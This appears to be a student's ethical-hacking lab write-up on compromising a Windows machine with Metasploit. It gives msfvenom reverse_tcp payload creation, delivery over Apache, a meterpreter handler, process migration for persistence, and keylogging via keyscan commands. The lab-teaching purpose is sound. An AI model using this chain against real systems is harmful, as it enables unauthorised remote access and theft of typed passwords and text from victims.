# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:

![Alt text](new/ifcon.png)

## STARTING METASPLOIT

Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.2.4 -f exe > fun.exe
## OUTPUT:

![Alt text](new/2.png)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:

![Alt text](new/3.png)

Start apache server
sudo systemctl apache2 start
## OUTPUT:

![Alt text](new/4.png)

Check the status of apache2
## OUTPUT:


![Alt text](new/5.png)



![Alt text](new/6.1.png)


![Alt text](new/6.2.png)
Invoke msfconsole:
## OUTPUT:

![Alt text](new/7.png)
Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:

![Alt text](new/8.png)

/home/elakya/ethical/lab06/Compromising-windows-using-Metasploit/images/commmand.png

Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:


![Alt text](new/9.png)

On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:

<img width="868" height="679" alt="image" src="https://github.com/user-attachments/assets/ae06e21c-3d9a-4f80-9dd4-130b3b326c07" />



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:

<img width="817" height="612" alt="image" src="https://github.com/user-attachments/assets/031857d1-f730-4b21-9d3c-f4b55f1f4b1b" />


On kali/parrot give the command exploit
## OUTPUT:

![Alt text](new/10.png)



To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:

![Alt text](new/11.png)


The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:

<img width="2816" height="352" alt="image" src="https://github.com/user-attachments/assets/e79e66ba-5023-4c80-b256-40a97499c6e5" />

at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:

<img width="456" height="362" alt="image" src="https://github.com/user-attachments/assets/a19ffd39-f276-42ee-8900-fd84de82d806" />




Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:
<img width="2816" height="352" alt="image" src="https://github.com/user-attachments/assets/6c8390d8-fd6b-4f3f-a928-0fdf26a91dbe" />




keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:
<img width="1842" height="544" alt="image" src="https://github.com/user-attachments/assets/454fe2c7-62a6-4cae-b556-ba38079a18c2" />


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
